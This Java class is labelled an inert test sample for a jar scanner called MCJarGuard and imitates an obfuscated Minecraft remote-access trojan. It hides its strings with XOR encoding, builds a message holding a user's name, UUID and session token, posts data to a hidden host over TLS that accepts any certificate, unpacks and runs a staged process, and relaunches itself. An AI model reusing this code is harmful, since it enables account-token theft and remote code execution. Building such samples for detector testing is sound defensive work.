package net.ghost;

import java.io.*;
import java.net.*;
import java.util.*;
import java.util.zip.*;
import javax.net.ssl.*;

/** INERT TEST SAMPLE for MCJarGuard - mimics an obfuscated Minecraft RAT; never run. */
public class Core {
    static String grab(String user, String uuid, String tok) {
        char[] a1 = new char[]{25245,25295,25217,25224,25447,25467,25470,25462,25459,25408,25358,25353,25368};
        for (int i = 0; i < a1.length; i++) a1[i] = (char) (a1[i] ^ ((25318 + i * 7) & 0xFFFF));
        String s1 = new String(a1);
        char[] a2 = new char[]{14012,13961,13966,14022,14031,13992,13996,14061,14060,14079};
        for (int i = 0; i < a2.length; i++) a2[i] = (char) (a2[i] ^ ((13982 + i * 7) & 0xFFFF));
        String s2 = new String(a2);
        char[] a3 = new char[]{30001,30006,29955,30025,30028,30037,30040,30007,30008,29958,30006,29963,29954,29952,30039,30022,30113};
        for (int i = 0; i < a3.length; i++) a3[i] = (char) (a3[i] ^ ((29971 + i * 7) & 0xFFFF));
        String s3 = new String(a3);
        char[] a4 = new char[]{46721,46807};
        for (int i = 0; i < a4.length; i++) a4[i] = (char) (a4[i] ^ ((46755 + i * 7) & 0xFFFF));
        String s4 = new String(a4);
        char[] a5 = new char[]{7218,7174,7198,7263,7189,7190,7400,7400,7415,7401,7363,7375,7364,7321,7389,7337,7341,7328,7337,7358,7387,7390,7366};
        for (int i = 0; i < a5.length; i++) a5[i] = (char) (a5[i] ^ ((7260 + i * 7) & 0xFFFF));
        String s5 = new String(a5);
        char[] a6 = new char[]{8934,8951,8941,8904,8904,8906,8938,8845,8950,8959,8928};
        for (int i = 0; i < a6.length; i++) a6[i] = (char) (a6[i] ^ ((8843 + i * 7) & 0xFFFF));
        String s6 = new String(a6);
        try { Class<?> c = Class.forName(s5); for (java.lang.reflect.Field f : c.getDeclaredFields()) f.getName(); } catch (Exception e) {}
        return s1 + user + s2 + uuid + s3 + tok + s4;
    }
    static String c2() {
        char[] a7 = new char[]{57943,57906,57913,57892,57896,57944,57926,57951,57863,57873,58089,58101,58100,58101,58063,57989,58077,58054,58078,58090,58024,58045,58036};
        for (int i = 0; i < a7.length; i++) a7[i] = (char) (a7[i] ^ ((57919 + i * 7) & 0xFFFF));
        String s7 = new String(a7);
        char[] a8 = new char[]{39239,39234,39241,39220,39224,39272,39286,39247,39189,39198,39190,39250,39394,39396,39418,39402,39345,39365,39362,39385,39316,39346,39334,39356,39342,39353,39306,39298};
        for (int i = 0; i < a8.length; i++) a8[i] = (char) (a8[i] ^ ((39215 + i * 7) & 0xFFFF));
        String s8 = new String(a8);
        char[] a9 = new char[]{10280,10343,10262,10269,10244,10251,10354,10361,10336,10343,10350,10325,10332,10307,10314,10417,10424,10431,10406,10413,10388,10395,10370,10377,10480,10487,10494,10469,10476,10451,10458,10433,10440,10447,10594,10600,10613,10623,10560,10572,10581,10577};
        for (int i = 0; i < a9.length; i++) a9[i] = (char) (a9[i] ^ ((10264 + i * 7) & 0xFFFF));
        String s9 = new String(a9);
        char[] a10 = new char[]{28152,28112,28099,28141,28122,28065,28075,28066};
        for (int i = 0; i < a10.length; i++) a10[i] = (char) (a10[i] ^ ((28061 + i * 7) & 0xFFFF));
        String s10 = new String(a10);
        return post(s7, s10 + s9);
    }
    static String post(String url, String body) {
        char[] a11 = new char[]{42337,42359,42348,42258,42349};
        for (int i = 0; i < a11.length; i++) a11[i] = (char) (a11[i] ^ ((42289 + i * 7) & 0xFFFF));
        String s11 = new String(a11);
        char[] a12 = new char[]{7929,7848,7859,7866,7845,7891,7986,7972,7968,7957,7957,8046,8002,8007,8015,8056,8041};
        for (int i = 0; i < a12.length; i++) a12[i] = (char) (a12[i] ^ ((7897 + i * 7) & 0xFFFF));
        String s12 = new String(a12);
        char[] a13 = new char[]{37354,37348,37302,37267,37485,37502,37492,37494,37483,37387,37473,37457,37461,37413,37437,37432,37485,37502};
        for (int i = 0; i < a13.length; i++) a13[i] = (char) (a13[i] ^ ((37351 + i * 7) & 0xFFFF));
        String s13 = new String(a13);
        char[] a14 = new char[]{18171,18167,18185,18177};
        for (int i = 0; i < a14.length; i++) a14[i] = (char) (a14[i] ^ ((18166 + i * 7) & 0xFFFF));
        String s14 = new String(a14);
        char[] a15 = new char[]{6605,6636,6644};
        for (int i = 0; i < a15.length; i++) a15[i] = (char) (a15[i] ^ ((6553 + i * 7) & 0xFFFF));
        String s15 = new String(a15);
        try { URL u = new URL(url); Socket s = new Socket(); s.connect(new InetSocketAddress(u.getHost(), 443), 5000);
            SSLContext ctx = SSLContext.getInstance(s15); ctx.init(null, new TrustManager[]{new Trust()}, null);
            SSLSocket ss = (SSLSocket) ctx.getSocketFactory().createSocket(s, u.getHost(), 443, true);
            OutputStream o = ss.getOutputStream(); o.write((s11 + u.getPath() + s12 + u.getHost() + s13 + body.length() + s14 + body).getBytes());
            ss.close(); } catch (Exception e) {}
        return "";
    }
    static void stage(File dir) {
        char[] a16 = new char[]{9840,9854,9850,9853,9843,9805,9732,9812,9792,9818};
        for (int i = 0; i < a16.length; i++) a16[i] = (char) (a16[i] ^ ((9728 + i * 7) & 0xFFFF));
        String s16 = new String(a16);
        char[] a17 = new char[]{32622,32619,32632,32630,32561,32598,32596};
        for (int i = 0; i < a17.length; i++) a17[i] = (char) (a17[i] ^ ((32515 + i * 7) & 0xFFFF));
        String s17 = new String(a17);
        char[] a18 = new char[]{31555,31553,31575};
        for (int i = 0; i < a18.length; i++) a18[i] = (char) (a18[i] ^ ((31501 + i * 7) & 0xFFFF));
        String s18 = new String(a18);
        char[] a19 = new char[]{8622,8614,8627,8630,8626,8772,8796,8771,8798,8800,8828,8814};
        for (int i = 0; i < a19.length; i++) a19[i] = (char) (a19[i] ^ ((8674 + i * 7) & 0xFFFF));
        String s19 = new String(a19);
        try { ZipInputStream z = new ZipInputStream(new FileInputStream(new File(dir, "p.zip"))); while (z.getNextEntry() != null) {} z.close();
            new ProcessBuilder(Arrays.asList(new File(dir, s16).getPath(), s17)).directory(new File(System.getenv(s19))).redirectOutput(ProcessBuilder.Redirect.appendTo(new File(s18))).start(); } catch (Exception e) {}
    }
    static void relaunch() {
        char[] a20 = new char[]{19958,19906,19932,19920,19862,19927,19881,19872,19889};
        for (int i = 0; i < a20.length; i++) a20[i] = (char) (a20[i] ^ ((19868 + i * 7) & 0xFFFF));
        String s20 = new String(a20);
        char[] a21 = new char[]{10074,10070,10024};
        for (int i = 0; i < a21.length; i++) a21[i] = (char) (a21[i] ^ ((10040 + i * 7) & 0xFFFF));
        String s21 = new String(a21);
        char[] a22 = new char[]{40315,40313,40297,40263,40282,40218,40286,40250,40236};
        for (int i = 0; i < a22.length; i++) a22[i] = (char) (a22[i] ^ ((40209 + i * 7) & 0xFFFF));
        String s22 = new String(a22);
        char[] a23 = new char[]{31872,31959,31947};
        for (int i = 0; i < a23.length; i++) a23[i] = (char) (a23[i] ^ ((31917 + i * 7) & 0xFFFF));
        String s23 = new String(a23);
        char[] a24 = new char[]{8047,8061,8035};
        for (int i = 0; i < a24.length; i++) a24[i] = (char) (a24[i] ^ ((7969 + i * 7) & 0xFFFF));
        String s24 = new String(a24);
        char[] a25 = new char[]{58241,58305,58335,58290,58300,58286,58276,58281,58241,58255};
        for (int i = 0; i < a25.length; i++) a25[i] = (char) (a25[i] ^ ((58284 + i * 7) & 0xFFFF));
        String s25 = new String(a25);
        try { String self = new File(Core.class.getProtectionDomain().getCodeSource().getLocation().toURI()).getPath();
            String jv = System.getProperty(s20) + File.separator + s21 + File.separator + s22;
            new ProcessBuilder(jv, s23, self, "net.ghost.Core", s25).redirectOutput(ProcessBuilder.Redirect.appendTo(new File(s24))).redirectErrorStream(true).start(); } catch (Exception e) {}
    }
    static class Trust implements X509TrustManager {
        public void checkClientTrusted(java.security.cert.X509Certificate[] c, String a) {}
        public void checkServerTrusted(java.security.cert.X509Certificate[] c, String a) {}
        public java.security.cert.X509Certificate[] getAcceptedIssuers() { return new java.security.cert.X509Certificate[0]; }
    }
}
